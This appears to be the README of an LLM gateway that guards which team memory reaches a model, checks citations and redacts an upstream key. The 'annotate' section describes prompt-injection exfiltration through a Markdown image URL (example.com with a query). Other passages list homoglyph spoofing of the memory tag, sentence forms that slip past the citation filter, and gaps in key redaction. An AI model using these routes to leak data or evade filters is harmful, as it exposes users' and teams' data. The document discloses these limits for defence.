# @engram/gateway

The gateway (card GV36, ADR [0074](../../docs/decisions/0074-the-gateway.md)): `POST /v1/chat/completions` in OpenAI's shape, in front of a model a team already uses. Each question is guarded first, as whoever asks it; what that person may read goes to the model in the memory tag; the reply streams back. A team changes one base URL. Back to the [root README](../../README.md).

**What it promises** is what the guard released to the model, not the reply. The reply may still carry what the caller's own messages held or what the model's weights hold; the gateway governs neither.

## Use

```sh
engram key create --keys keys.json --as person:dana --source user --expires 2027-06-01T00:00:00Z
ENGRAM_GATEWAY_UPSTREAM_KEY=... engram gateway --upstream https://models.example/v1 --keys keys.json --db engram.db
```

Point any OpenAI client at `http://127.0.0.1:7315/v1` with the Engram key as its API key. A local model server is an upstream too: `--upstream http://127.0.0.1:8080/v1`, with no key. To try it with no keys, `--insecure-loopback --as person:dana` guards every request as dana.

A log has one writer. The gateway takes the log's writer lease when it opens it, as `engram serve` does, so on a log the other already serves it is refused, naming the holder. Local commands beside it take no lease.

## Modes

| | `annotate` (default) | `strict` |
|---|---|---|
| for | ordinary chat | short answers from a model told to cite every sentence, for a reader who will check |
| the reply | passes as it streams, but for the exceptions below | as the model wrote it when every sentence cites a released item, else one sentence saying it was withheld |
| citations | each checked: `verified` when the item was released for this request | any other withholds the reply |
| tools, JSON formats, log probabilities | pass | refused (400) |
| nothing released | the model is asked without memory | a sentence that says so, and no model is asked |

## What strict is for

`strict` gives the whole reply, byte for byte as the model wrote it, or none of it. It never shows a part, because what is left out can deny what is shown: of `These rumours are false. Smith left [<id>].` the second sentence alone would say the opposite.

So **strict does not stream**. Until the reply has ended a client that asked for a stream gets only the comment `: waiting`, every ten seconds, and then the answer in one piece. The comments start once the upstream has begun to answer: one that sends nothing at all until its first word leaves the client with nothing until then.

It is for short answers from a model that does as it is told. The gateway tells it to cite an item after every sentence and to write nothing else. A reply is withheld, and `engram.withheld` says why, when:

- `uncited`: something in it cites nothing that was released. An opening ("Yes.", "Here is what I found:"), a heading, a closing remark and a citation of anything else each do that. So does a sentence that only looks like two: where a stop might end a sentence, both sides must cite, but for numbers, addresses and a few short forms (`Gov. Hill left [<id>].` is withheld, `Dr. Hill left [<id>].` is not). Words after a citation need one of their own, unless a comma, semicolon or colon is written right after it;
- `not_prose`: it holds HTML, character references, a Markdown link or picture, a table, emoji, or characters that are not seen or that turn the text's direction;
- `too_long`: over 100,000 characters, or over 8,000 without a stop;
- `cut`: the model did not end the reply itself: the connection broke, a length limit or a filter ended it, or it turned to a tool, though strict offers it none. The choice's `finish_reason` is the upstream's own when it is one of OpenAI's (`stop`, `length`, `content_filter`, `tool_calls`, `function_call`), and `content_filter` for any other word or none. A server that ends its replies with another word than `stop`, or with none, has every one withheld for this: try one answer before turning `strict` on.

For anything else, use `annotate`.

**What a citation shows** is that an item was released to the model for this person. It does not show that the item supports the sentence, and nothing here checks that it does. So these pass, and a reader who will act on an answer opens what it cites:

- a claim the item does not make: `The password is hunter2 [<id>].`
- a clause after the citation and a comma, semicolon or colon: `The freeze starts Monday [<id>], and the password is hunter2.`
- something before it that no stop ends, whatever mark stands there (a dash, a hyphen, a middle dot, a colon, a bracket, nothing): `The password is hunter2 - The freeze starts Monday [<id>].`; or whose stop has a small letter right after it: `hunter2.the freeze`;
- a sentence before it that ended in a short form: `hunter2, etc. the freeze starts Monday [<id>].`, `hunter2, says the Prof. Hill starts Monday [<id>].`
- a sentence that ends in a number with a digit right after its stop, since a stop inside a number is part of the number: `The code is 4417.7 people know [<id>].`
- a line of a script that writes no stops, such as Thai.

`test/strict.test.ts` holds each of these lists.

## What annotate changes in a reply

Every value the upstream sent passes but for these; `src/out.ts` writes them all again as JSON, and nothing leaves the gateway another way, so spacing and very large numbers may differ. A field named `engram` is the gateway's alone, so an upstream's is taken out. The upstream's key is taken out (below). In a stream, a comment, or an event's name or id, comes as the comment `: waiting`; no character that some client takes for a line end is written as it is; an error in the middle comes as the gateway's own error; and an event that is not JSON, or that names a choice the request did not ask for, ends the reply as not whole. Only the first 5,000 brackets of a text are checked as citations.

**A picture in a reply passes in `annotate`.** `![](https://example.com/?q=...)` is Markdown for one, and a client that draws it fetches that address at once, with whatever the model wrote into it. Text planted in a memory, or in the caller's own messages, can ask a model for exactly that, and so send what was released to another site. The gateway does not read replies for it: show `annotate`'s replies in a client that draws no picture from an address you do not trust, or use `strict`, which withholds them.

**The upstream's key** is replaced by `***` in errors, replies, metadata and streams, also when it is split between events: a text put together again is the upstream's whole text with the key taken out, however it was cut, and may come some characters later for it. A reply that ends in more than half of the key, and at least eight characters of it, ends in `***` as well. What that cannot catch: a key written another way than it is (encoded, spaced, in another case); one spread over two fields or two choices; one split between two events of a field that clients do not join, such as a tool's name or a call's id, which are sent whole so that they arrive whole, or of one that a client of your own joins and neither the openai library nor pi's client does; one that log probabilities, when the caller asks for them, spell out token by token; and a key shorter than eight characters, which is left alone because a stand-in such as `ollama` is also a word.

## What the caller's own request keeps

Every opener of the memory tag in it is defused: `<`, its look-alikes and its references, before the word `engram`. So the caller's text cannot write that tag as the gateway writes it. It can still write something a model may take for it: a word made to look like `engram`, with a letter of another alphabet or an unseen character inside it, is not changed, and neither is prose that claims to be memory.

The memory comes as a second system message when the request has one of its own. Most servers take several; some models' chat templates refuse any but the first, which their server then answers as an error. Nothing here merges the two, since the caller's own message is not the gateway's to edit.

## What a caller sends and gets

Request headers, all optional: `x-engram-audience` (who else will see the answer, actor ids separated by commas: only what everyone may read is released), `x-engram-purpose` (one of the policy's purposes), `x-engram-mode: strict`.

Reply headers: `x-engram-mode`, `x-engram-asker`, `x-engram-guard` (`complete`; `cut`, a shorter context; `undecided`, the deadline left nothing; `none`, no question in words), `x-engram-guard-cut`, `x-engram-read-id` (for `engram explain`), `x-engram-released` (ids) and `x-engram-label` (the AI label). The same, with the citations and whether the reply is whole, is in the field `engram` of a whole reply, and of a stream's last chunk before `[DONE]`.

## What a busy log looks like

Each guard has a deadline (`--deadline-ms`, 50 ms unless you say otherwise), and it must take the log's lock to record what it releases. When other work holds the lock past the deadline, the guard decides nothing and releases nothing. `annotate` then sends the question on without memory, with `x-engram-guard: undecided` and `x-engram-guard-cut: engram/guard/deadline; stage=lock` in the reply's headers, no `x-engram-read-id`, and a label saying that no memory was released; `strict` answers with the refusal and asks no model. So on a busy log chat goes on, its answers know nothing of the team's memory, and nothing else tells the person reading them.

An operator should count `undecided` replies. A few after a start, or during a long write, are expected. A steady share means the log is too busy for the deadline: give it more time, or give the log less to do. `cut` is the milder case: the guard released some of what it found, or none of it when it ran out of time before it had any.

The first question after the connection to a Postgres log was lost and made again takes longer than the ones after it. Under the default 50 ms it may run out of time and go on without memory, with `x-engram-guard: cut` and an empty `x-engram-released`; ask it again.

## How many guards at once

Guards are admitted as `engram serve` admits them (`--guard-admission`, on unless `off`): at most 64 held at once and 8 of one asker's, 10 a second for each asker with a burst of 20, and a second's wait. A guard refused releases nothing, records nothing and calls no model: 503 when the queue is full or the wait too long, 429 when its asker is past its rate or its share, each with Retry-After. A request with no user text runs no guard, so nothing paces it, and in `annotate` it reaches the model with no memory in it even when the log's lease is lost. A caller who leaves while its guard waits keeps its place until its turn; the guard then runs and its read is recorded, and the model is not called.

Wrong keys are counted as `engram serve` counts them, once a request. Behind a TLS proxy name it with `--trusted-proxy <address>`, or no client can be told from another.

What was refused is in no log. The gateway says the counts on stderr, each minute they move, and when it stops.

## What it can find

The gateway always finds memory by the plane's text index, over every store, and has no flag for anything else.

- **It knows what the log holds**: every item written through the plane, and every record adopted from the store. The store itself is never asked.
- **A record another tool wrote into the store** is not indexed until the gateway has adopted it, in a pass when it starts and one a minute after that. Until then no question finds it.
- **A store's own search is not used**, so neither is a search by meaning such as Mem0's. A question finds an item only by a word they share: whole words, no stemming (`start` does not find `starts`), common words left out.
- **A question with no word left in it** ("why?") finds nothing.

`engram doctor` says whether the index agrees with the log, and `engram log rebuild` builds it again.

## When something fails

| what | answer | the model |
|---|---|---|
| no credential, or a wrong one | 401 | not called |
| too many wrong keys, for the key's id or from the client | 429, with Retry-After | not called |
| an audience id nothing is held for | 400, the same words whichever id | not called |
| the guard refused by admission control | 503 (the queue, the wait) or 429 (the asker's rate or share), with Retry-After | not called |
| the log's lease was taken by another server | 503 `lease_lost`, at `GET /health` too: stop this gateway | not called |
| the connection to the log's database was lost | 503 `log_unavailable`: ask again (the lost guard's read may be on record); at `GET /health` only once it is closed for good | not called |
| the guard could not decide or record for another reason | 503 `guard_unavailable` | not called |
| the guard's deadline passed | 200, `x-engram-guard` says what was released | `annotate` yes; `strict` only if something was |
| the upstream unreachable, silent, or refusing its key | 502, 504, 502 | called at most once, never again |
| a reply longer than half an hour, or too large | 504 or 502, or in a stream as one that stops | its call is ended |
| the upstream refusing the request | its own 4xx | called once |
| the upstream stopping mid-reply | a last chunk with `complete: false`, an error event, no `[DONE]` | |
| the caller hanging up | the upstream's call is ended | |

## Main modules

| module | what it holds |
|---|---|
| `src/app.ts` | `createGateway`: the request path, and the server's app it asks the guard of |
| `src/route.ts`, `src/json.ts` | the request read with the place of every value, so the memory message and each defused string are spliced into the caller's own bytes |
| `src/guard.ts` | `POST /guard` asked as the caller, and every way it can release nothing |
| `src/upstream.ts` | the one call: its URL's rules, its key, its timeouts, its errors |
| `src/defuse.ts` | the memory tag's openers defused in a caller's text, in time proportional to it |
| `src/sse.ts`, `src/redact.ts` | the server-sent events read and written; the upstream's key taken out of what it says |
| `src/out.ts` | the one place that writes an answer: every value redacted, every line end escaped |
| `src/stream.ts`, `src/strict.ts` | both modes' replies as values, `annotate`'s citation scan, `strict`'s one decision |
| `src/meta.ts` | the headers, the label, the metadata |
| `src/main.ts` | `listenGateway`, the process |
| `src/probe.ts` | one question through a running gateway, for the MCP tool `engram_gateway_probe`, which asks the gateway `ENGRAM_GATEWAY_URL` names or the one on this machine's port 7315, and no other |
| `bench/ttft.ts` | the added time to the first token, in pairs (`make gateway-ttft`); **not measured yet** |

## Test

```sh
make test-one T=packages/gateway/test/gateway.test.ts    # against a scripted upstream in process
make test-one T=packages/gateway/test/strict.test.ts     # strict's filter, however a reply is cut
make test-one T=packages/gateway/test/review.test.ts     # what the card's independent review found, each closed
make test-one T=packages/gateway/test/wire.test.ts       # the event reader and the key's redaction
make test-one T=packages/gateway/test/out.test.ts        # everything leaves by one place, redacted, on lines of its own
make test-one T=packages/gateway/test/limits.test.ts     # a caller who leaves the queue; what a wrong key costs
make test-one T=packages/gateway/test/log-lost.test.ts   # a log another server took, or whose connection was lost
make test-one T=packages/gateway/test/credentials-live.test.ts  # a credential narrowed between two requests
make test-one T=packages/cli/test/gateway.test.ts        # the command, doctor's check, the MCP probe
make test-one T=packages/cli/test/gateway-lost.test.ts   # a connection lost at a guard's commit; a gateway killed
```

## What is next

- Card GV17: the sentence gate, a measured prototype in this stream. In `strict` the reply is held until it ends, so the gate reads it whole there; it is a stream only in `annotate`. `strict.ts` finds where a sentence might end; there is no check route and will be none.
- Card GV16: a team answer through `strict`.
